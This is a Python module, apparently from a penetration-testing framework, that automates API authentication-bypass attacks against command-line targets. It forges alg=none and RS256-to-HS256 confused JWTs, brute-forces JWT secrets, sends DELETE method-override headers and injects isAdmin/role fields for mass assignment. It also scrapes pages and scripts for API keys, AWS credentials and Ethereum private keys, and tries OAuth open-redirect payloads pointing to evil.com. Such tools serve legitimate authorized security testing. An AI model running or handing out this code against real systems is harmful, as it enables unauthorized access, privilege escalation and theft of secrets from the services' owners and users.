#!/usr/bin/env python3
"""
api_auth_bypass.py - API Authentication Bypass Attack Chains

Covers:
- JWT algorithm confusion (none/RS256→HS256)
- JWT secret bruteforce
- Missing auth header bypass
- HTTP method override bypass
- Mass assignment / parameter pollution
- API key exposure in JS/responses
- OAuth token leaks & redirect abuse
"""

import requests
import base64
import json
import hmac
import hashlib
import re
import sys
from urllib.parse import urljoin, urlparse
from typing import List, Dict, Optional

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

requests.packages.urllib3.disable_warnings()

FINDINGS = []

def finding(severity, title, url, detail, evidence=""):
    f = {
        "module": "api_auth_bypass",
        "severity": severity,
        "title": title,
        "url": url,
        "detail": detail,
        "evidence": evidence
    }
    FINDINGS.append(f)
    color = {"CRITICAL": "\033[1;31m", "HIGH": "\033[0;31m", "MEDIUM": "\033[0;33m", "LOW": "\033[0;34m"}.get(severity, "")
    print(f"{color}[{severity}]\033[0m {title} → {url}")
    if evidence:
        print(f"   {evidence[:200]}")


def _b64url_decode(s):
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s)

def _b64url_encode(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


# ─────────────────────────────────────────────────────────
# JWT Attacks
# ─────────────────────────────────────────────────────────

def jwt_none_alg(token: str) -> str:
    """Craft a JWT with alg=none, signature stripped."""
    parts = token.split(".")
    if len(parts) != 3:
        return token
    header = json.loads(_b64url_decode(parts[0]))
    header["alg"] = "none"
    new_header = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    return f"{new_header}.{parts[1]}."


def jwt_hs256_confusion(token: str, public_key: str) -> str:
    """RS256 → HS256 confusion: sign with public key as HMAC secret."""
    parts = token.split(".")
    if len(parts) != 3:
        return token
    header = json.loads(_b64url_decode(parts[0]))
    header["alg"] = "HS256"
    new_header = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    msg = f"{new_header}.{parts[1]}".encode()
    sig = hmac.new(public_key.encode(), msg, hashlib.sha256).digest()
    return f"{new_header}.{parts[1]}.{_b64url_encode(sig)}"


def jwt_bruteforce(token: str, wordlist: List[str]) -> Optional[str]:
    """Bruteforce HS256 JWT secret."""
    parts = token.split(".")
    if len(parts) != 3:
        return None
    msg = f"{parts[0]}.{parts[1]}".encode()
    sig = _b64url_decode(parts[2])
    for secret in wordlist:
        candidate = hmac.new(secret.encode(), msg, hashlib.sha256).digest()
        if candidate == sig:
            return secret
    return None


def test_jwt_bypass(url: str, token: str, session: requests.Session):
    """Test JWT auth bypass variants against a protected endpoint."""
    headers_base = {"Authorization": f"Bearer {token}"}

    # Baseline
    r = session.get(url, headers=headers_base, verify=False, timeout=10)
    baseline_len = len(r.text)
    baseline_code = r.status_code

    # none alg
    forged = jwt_none_alg(token)
    r2 = session.get(url, headers={"Authorization": f"Bearer {forged}"}, verify=False, timeout=10)
    if r2.status_code == baseline_code and abs(len(r2.text) - baseline_len) < 100:
        finding("CRITICAL", "JWT alg=none bypass accepted",
                url, "Server accepted token with alg=none", r2.text[:300])

    # No token
    r3 = session.get(url, verify=False, timeout=10)
    if r3.status_code not in [401, 403]:
        finding("HIGH", "Auth endpoint reachable without token",
                url, f"HTTP {r3.status_code} without Authorization header", r3.text[:200])


# ─────────────────────────────────────────────────────────
# Method Override Bypass
# ─────────────────────────────────────────────────────────

OVERRIDE_HEADERS = [
    "X-HTTP-Method-Override",
    "X-Method-Override",
    "X-HTTP-Method",
    "_method",
]

def test_method_override(url: str, session: requests.Session):
    for h in OVERRIDE_HEADERS:
        try:
            r = session.post(url, headers={h: "DELETE"}, verify=False, timeout=10)
            if r.status_code not in [404, 405]:
                finding("MEDIUM", f"HTTP method override via {h}",
                        url, f"POST with {h}:DELETE → {r.status_code}", r.text[:200])
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# API Key Exposure
# ─────────────────────────────────────────────────────────

API_KEY_PATTERNS = [
    r'(?i)(api[_-]?key|apikey|api[_-]?secret|token)\s*[:=]\s*["\']?([A-Za-z0-9\-_]{20,})',
    r'(?i)(Authorization:\s*Bearer\s+)([A-Za-z0-9\-_\.]+)',
    r'(?i)(aws_access_key_id|aws_secret_access_key)\s*[:=]\s*([A-Za-z0-9/+]{20,})',
    r'(?i)(private[_-]?key|secret[_-]?key)\s*[:=]\s*["\']?([A-Za-z0-9\-_]{20,})',
    r'0x[a-fA-F0-9]{64}',  # Ethereum private key pattern
]

def scan_response_for_keys(url: str, text: str):
    for pattern in API_KEY_PATTERNS:
        matches = re.findall(pattern, text)
        for m in matches:
            secret = m if isinstance(m, str) else m[-1]
            finding("HIGH", "API key/secret exposed in response",
                    url, f"Pattern matched: {pattern[:50]}", secret[:80])


def crawl_js_for_keys(url: str, session: requests.Session):
    """Fetch a page and its JS files, hunt for hardcoded keys."""
    try:
        r = session.get(url, verify=False, timeout=10)
        scan_response_for_keys(url, r.text)

        # Find script tags
        scripts = re.findall(r'<script[^>]+src=["\']([^"\']+\.js[^"\']*)["\']', r.text)
        for src in scripts[:20]:
            js_url = urljoin(url, src)
            try:
                rj = session.get(js_url, verify=False, timeout=10)
                scan_response_for_keys(js_url, rj.text)
            except Exception:
                pass
    except Exception as e:
        pass


# ─────────────────────────────────────────────────────────
# Mass Assignment / Parameter Pollution
# ─────────────────────────────────────────────────────────

PRIV_PARAMS = ["isAdmin", "is_admin", "admin", "role", "privilege", "superuser",
               "user_type", "accountType", "permissions", "verified", "active"]

def test_mass_assignment(url: str, session: requests.Session, existing_body: dict = None):
    """Inject privilege escalation params into POST/PUT requests."""
    base_body = existing_body or {"username": "testuser", "email": "test@test.com"}
    for param in PRIV_PARAMS:
        payload = {**base_body, param: True}
        try:
            r = session.post(url, json=payload, verify=False, timeout=10)
            if r.status_code in [200, 201]:
                resp_text = r.text.lower()
                if any(p.lower() in resp_text for p in PRIV_PARAMS):
                    finding("HIGH", f"Potential mass assignment: {param}",
                            url, f"Server accepted {param}=True in body", r.text[:200])
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# OAuth / Token Endpoint Abuse
# ─────────────────────────────────────────────────────────

def test_oauth_redirect(base_url: str, session: requests.Session):
    """Test open redirect in OAuth callback."""
    payloads = [
        "https://evil.com",
        "//evil.com",
        "https://trusted.com.evil.com",
        "javascript:alert(1)",
    ]
    oauth_paths = ["/oauth/callback", "/auth/callback", "/login/oauth/callback",
                   "/connect/callback", "/api/auth/callback"]

    for path in oauth_paths:
        url = urljoin(base_url, path)
        for redirect in payloads:
            try:
                r = session.get(f"{url}?redirect_uri={redirect}&code=test",
                                verify=False, timeout=10, allow_redirects=False)
                loc = r.headers.get("Location", "")
                if "evil.com" in loc:
                    finding("HIGH", "OAuth open redirect",
                            url, f"redirect_uri={redirect} accepted", f"Location: {loc}")
            except Exception:
                pass


# ─────────────────────────────────────────────────────────
# Main runner
# ─────────────────────────────────────────────────────────

def run(targets: List[str], jwt_token: str = None, wordlist_path: str = None):
    session = requests.Session()
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)",
        "Accept": "application/json"
    })

    wordlist = []
    if wordlist_path:
        try:
            wordlist = open(wordlist_path).read().splitlines()
        except Exception:
            pass

    for target in targets:
        ok, reason = probe_reachable(session, target)
        if not ok:
            unreachable_report(__name__, target, reason)
            continue

        print(f"\n\033[1;35m[*] API Auth Bypass → {target}\033[0m")

        crawl_js_for_keys(target, session)
        test_method_override(target, session)
        test_mass_assignment(target, session)
        test_oauth_redirect(target, session)

        if jwt_token:
            test_jwt_bypass(target, jwt_token, session)
            if wordlist:
                secret = jwt_bruteforce(jwt_token, wordlist)
                if secret:
                    finding("CRITICAL", "JWT secret cracked",
                            target, f"Secret: {secret}", "")

    return FINDINGS


if __name__ == "__main__":
    targets = sys.argv[1:] or ["http://localhost:8080"]
    results = run(targets)
    print(f"\n[+] {len(results)} findings")
